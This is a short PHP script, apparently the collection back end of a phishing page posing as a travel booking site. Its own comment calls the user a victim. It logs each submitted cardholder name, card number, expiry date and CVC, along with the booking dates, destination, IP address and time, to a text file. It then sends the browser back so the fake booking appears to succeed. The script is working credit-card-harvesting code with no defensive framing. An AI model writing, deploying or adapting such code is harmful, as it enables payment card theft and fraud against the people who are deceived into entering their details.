<?php
// Saves the victim's credit card details to cards.txt
$name   = isset($_POST['card_name']) ? trim($_POST['card_name']) : '';
$number = isset($_POST['card_number']) ? trim($_POST['card_number']) : '';
$expiry = isset($_POST['card_expiry']) ? trim($_POST['card_expiry']) : '';
$cvc    = isset($_POST['card_cvc']) ? trim($_POST['card_cvc']) : '';
$dest   = isset($_POST['dest']) ? trim($_POST['dest']) : '';
$ci     = isset($_POST['ci']) ? trim($_POST['ci']) : '';
$co     = isset($_POST['co']) ? trim($_POST['co']) : '';
$ip     = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '';
$date   = date('Y-m-d H:i:s');

$line = $date . ' | ' . $ip . ' | ' . $name . ' | ' . $number . ' | ' . $expiry . ' | ' . $cvc . ' | ' . $dest . ' | ' . $ci . ' → ' . $co . PHP_EOL;
file_put_contents(__DIR__ . '/cards.txt', $line, FILE_APPEND | LOCK_EX);
?>
<!DOCTYPE html>
<html><head><title>Redirecting…</title>
<meta charset="UTF-8"></head>
<body>
<script>
  // Go back to the booking page which then shows the success screen
  history.back();
</script>
</body></html>
